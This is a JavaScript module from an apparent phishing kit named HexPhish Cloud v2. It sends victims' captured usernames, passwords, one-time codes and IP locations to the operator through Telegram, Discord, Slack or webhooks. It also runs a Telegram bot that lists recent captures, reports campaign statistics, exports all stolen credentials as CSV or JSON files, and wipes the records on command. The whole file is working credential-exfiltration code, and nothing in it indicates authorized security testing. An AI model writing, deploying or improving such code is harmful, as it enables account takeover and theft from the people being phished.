/**
 * HexPhish Cloud v2 — real-time alerts (Telegram, Discord, generic webhook, Sheets)
 * and the Telegram bot webhook (/latest, /stats, /campaigns, /export, /clear).
 * Author: hexvora777
 */
import { decryptRows, purgeExpired } from "./db.js";
import { buildCsv, constantTimeEqual, esc } from "./util.js";

const NOTIFY_TIMEOUT_MS = 8000;

async function postJson(url, body, headers = {}) {
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), NOTIFY_TIMEOUT_MS);
  try {
    const res = await fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/json", ...headers },
      body: JSON.stringify(body),
      signal: controller.signal,
    });
    return { ok: res.ok, status: res.status };
  } catch (err) {
    return { ok: false, status: 0, error: String(err && err.message ? err.message : err) };
  } finally {
    clearTimeout(timer);
  }
}

export async function sendTelegram(env, text, extra = {}) {
  if (!env.TELEGRAM_BOT_TOKEN || !env.TELEGRAM_CHAT_ID) return { ok: false, skipped: true };
  return postJson(
    `https://api.telegram.org/bot${env.TELEGRAM_BOT_TOKEN}/sendMessage`,
    {
      chat_id: env.TELEGRAM_CHAT_ID,
      text: String(text).slice(0, 4050),
      parse_mode: "HTML",
      disable_web_page_preview: true,
      ...extra,
    }
  );
}

export async function sendTelegramDocument(env, filename, content, mime, caption = "") {
  if (!env.TELEGRAM_BOT_TOKEN || !env.TELEGRAM_CHAT_ID) return { ok: false, skipped: true };
  try {
    const form = new FormData();
    form.append("chat_id", String(env.TELEGRAM_CHAT_ID));
    if (caption) form.append("caption", caption.slice(0, 1000));
    form.append("document", new Blob([content], { type: mime }), filename);
    const res = await fetch(`https://api.telegram.org/bot${env.TELEGRAM_BOT_TOKEN}/sendDocument`, {
      method: "POST",
      body: form,
    });
    return { ok: res.ok, status: res.status };
  } catch (err) {
    return { ok: false, status: 0, error: String(err && err.message ? err.message : err) };
  }
}

function formatAlert(event) {
  const lines = [
    `<b>HexPhish · ${esc(String(event.kind || "event").toUpperCase())}</b>`,
    `<b>Campaign:</b> ${esc(event.campaign || "-")}`,
    `<b>Target:</b> ${esc(event.target || "-")}`,
  ];
  if (event.username) lines.push(`<b>Username:</b> <code>${esc(event.username)}</code>`);
  if (event.password) lines.push(`<b>Password:</b> <code>${esc(event.password)}</code>`);
  if (event.otp) lines.push(`<b>OTP:</b> <code>${esc(event.otp)}</code>`);
  const place = [event.city, event.country].filter(Boolean).join(", ");
  lines.push(`<b>IP:</b> ${esc(event.ip || "-")}${place ? ` (${esc(place)})` : ""}`);
  if (event.source) lines.push(`<b>Source:</b> ${esc(event.source)}`);
  if (event.raw) lines.push(`<pre>${esc(String(event.raw).slice(0, 900))}</pre>`);
  return lines.join("\n");
}

/**
 * Fan out a new event to every configured channel. Never throws.
 * Channels: Telegram, Discord webhook, generic JSON webhook (Slack/Make/Zapier/
 * Google Apps Script/Sheets), and optional email-less ntfy-style URLs.
 */
export async function notifyEvent(env, settings, event) {
  try {
    if (settings.notify_enabled === "0") return { sent: [] };
    const kinds = String(settings.notify_kinds || "credential,otp")
      .split(",").map((s) => s.trim()).filter(Boolean);
    if (kinds.length && !kinds.includes(event.kind)) return { sent: [] };

    const tasks = [];
    if (env.TELEGRAM_BOT_TOKEN && env.TELEGRAM_CHAT_ID) {
      tasks.push(sendTelegram(env, formatAlert(event)).then((r) => ({ channel: "telegram", ...r })));
    }
    const webhook = env.NOTIFY_WEBHOOK || settings.webhook_url || "";
    if (webhook) {
      if (/discord(?:app)?\.com\/api\/webhooks/i.test(webhook)) {
        const content = formatAlert(event).replace(/<[^>]+>/g, "").slice(0, 1900);
        tasks.push(postJson(webhook, { content, username: "HexPhish" }).then((r) => ({ channel: "discord", ...r })));
      } else if (/hooks\.slack\.com/i.test(webhook)) {
        const text = formatAlert(event).replace(/<[^>]+>/g, "").slice(0, 3000);
        tasks.push(postJson(webhook, { text }).then((r) => ({ channel: "slack", ...r })));
      } else {
        const payload = {
          event: "capture",
          kind: event.kind,
          campaign: event.campaign,
          target: event.target,
          username: event.username,
          password: event.password,
          otp: event.otp,
          ip: event.ip,
          country: event.country,
          city: event.city,
          source: event.source,
          raw: event.raw,
          created_at: new Date().toISOString(),
        };
        tasks.push(postJson(webhook, payload).then((r) => ({ channel: "webhook", ...r })));
      }
    }
    if (!tasks.length) return { sent: [] };
    const results = await Promise.all(tasks);
    return { sent: results };
  } catch {
    return { sent: [] };
  }
}

// ---------------------------------------------------------------- Telegram bot

function tgReply(env, chatId, text) {
  return postJson(`https://api.telegram.org/bot${env.TELEGRAM_BOT_TOKEN}/sendMessage`, {
    chat_id: chatId,
    text: String(text).slice(0, 4050),
    parse_mode: "HTML",
    disable_web_page_preview: true,
  });
}

async function buildStatsText(env) {
  const kindRows = await env.DB.prepare("SELECT kind, COUNT(*) AS n FROM events GROUP BY kind").all();
  const totalRow = await env.DB.prepare("SELECT COUNT(*) AS n FROM events").first();
  const campRow = await env.DB.prepare("SELECT COUNT(DISTINCT campaign) AS n FROM events WHERE campaign != ''").first();
  const parts = (kindRows.results || []).map((r) => `${r.kind}: <b>${r.n}</b>`);
  return [
    "<b>HexPhish stats</b>",
    parts.length ? parts.join(" · ") : "No events yet.",
    `Total events: <b>${totalRow?.n || 0}</b>`,
    `Campaigns: <b>${campRow?.n || 0}</b>`,
  ].join("\n");
}

async function latestEvents(env, limit = 5) {
  const rows = await env.DB.prepare(
    "SELECT * FROM events ORDER BY id DESC LIMIT ?"
  ).bind(Math.max(1, Math.min(limit, 20))).all();
  return decryptRows(env, rows.results || []);
}

function eventLine(e) {
  const cred = e.kind === "credential" || e.kind === "otp"
    ? ` · <code>${esc(e.username || "")}</code> / <code>${esc(e.kind === "otp" ? e.otp : e.password)}</code>`
    : "";
  return `#${e.id} <b>${esc(e.kind)}</b> ${esc(e.campaign || "-")}${cred} · ${esc(e.ip || "-")}`;
}

/** Handle a Telegram update. Returns {ok, handled}. Never throws. */
export async function handleTelegramUpdate(env, update, secretHeader) {
  try {
    if (!env.TELEGRAM_BOT_TOKEN) return { ok: false, error: "telegram not configured" };
    if (env.TELEGRAM_WEBHOOK_SECRET && !constantTimeEqual(secretHeader || "", env.TELEGRAM_WEBHOOK_SECRET)) {
      return { ok: false, error: "unauthorized" };
    }
    const message = update && (update.message || update.edited_message);
    if (!message || !message.chat) return { ok: true, handled: false };
    const chatId = String(message.chat.id);
    if (!env.TELEGRAM_CHAT_ID || !constantTimeEqual(chatId, String(env.TELEGRAM_CHAT_ID))) {
      return { ok: true, handled: false, reason: "chat not allowed" };
    }
    const text = String(message.text || "").trim();
    const [rawCmd, ...args] = text.split(/\s+/);
    const cmd = rawCmd.replace(/@\w+$/, "").toLowerCase();

    if (cmd === "/start" || cmd === "/help") {
      await tgReply(env, chatId, [
        "<b>HexPhish bot</b>",
        "/latest [n] — latest captures (default 5)",
        "/stats — totals by kind",
        "/campaigns — campaigns + event counts",
        "/export csv|json — download all captures",
        "/clear confirm — delete all events",
      ].join("\n"));
    } else if (cmd === "/latest") {
      const n = parseInt(args[0] || "5", 10) || 5;
      const events = await latestEvents(env, n);
      await tgReply(env, chatId, events.length
        ? "<b>Latest captures</b>\n" + events.map(eventLine).join("\n")
        : "No events yet.");
    } else if (cmd === "/stats") {
      await tgReply(env, chatId, await buildStatsText(env));
    } else if (cmd === "/campaigns") {
      const rows = await env.DB.prepare(
        "SELECT campaign, COUNT(*) AS n FROM events WHERE campaign != '' GROUP BY campaign ORDER BY n DESC LIMIT 20"
      ).all();
      const list = rows.results || [];
      await tgReply(env, chatId, list.length
        ? "<b>Campaigns</b>\n" + list.map((r) => `• ${esc(r.campaign)} — ${r.n} events`).join("\n")
        : "No campaigns with events yet.");
    } else if (cmd === "/export") {
      const fmt = (args[0] || "csv").toLowerCase();
      const rows = await env.DB.prepare("SELECT * FROM events ORDER BY id DESC LIMIT 10000").all();
      const events = await decryptRows(env, rows.results || []);
      if (fmt === "json") {
        await sendTelegramDocument(env, "captures.json", JSON.stringify({ exported_at: new Date().toISOString(), events }, null, 2), "application/json", `${events.length} events`);
      } else {
        const cols = ["id", "created_at", "kind", "campaign", "target", "username", "password", "otp", "ip", "country", "city", "source", "variant", "raw"];
        await sendTelegramDocument(env, "captures.csv", "\uFEFF" + buildCsv(cols, events), "text/csv", `${events.length} events`);
      }
    } else if (cmd === "/clear") {
      if ((args[0] || "").toLowerCase() !== "confirm") {
        await tgReply(env, chatId, "Send <code>/clear confirm</code> to delete all events.");
      } else {
        await env.DB.prepare("DELETE FROM events").run();
        await tgReply(env, chatId, "All events deleted.");
      }
    } else if (cmd === "/purge") {
      const rows = await env.DB.prepare("SELECT value FROM settings WHERE key = 'retention_days'").first();
      const n = await purgeExpired(env, rows?.value || 0);
      await tgReply(env, chatId, n ? `Purged ${n} expired events.` : "Retention is not configured or nothing to purge.");
    } else if (text) {
      await tgReply(env, chatId, "Unknown command. Send /help for the command list.");
    }
    return { ok: true, handled: true, command: cmd };
  } catch (err) {
    return { ok: false, error: String(err && err.message ? err.message : err) };
  }
}
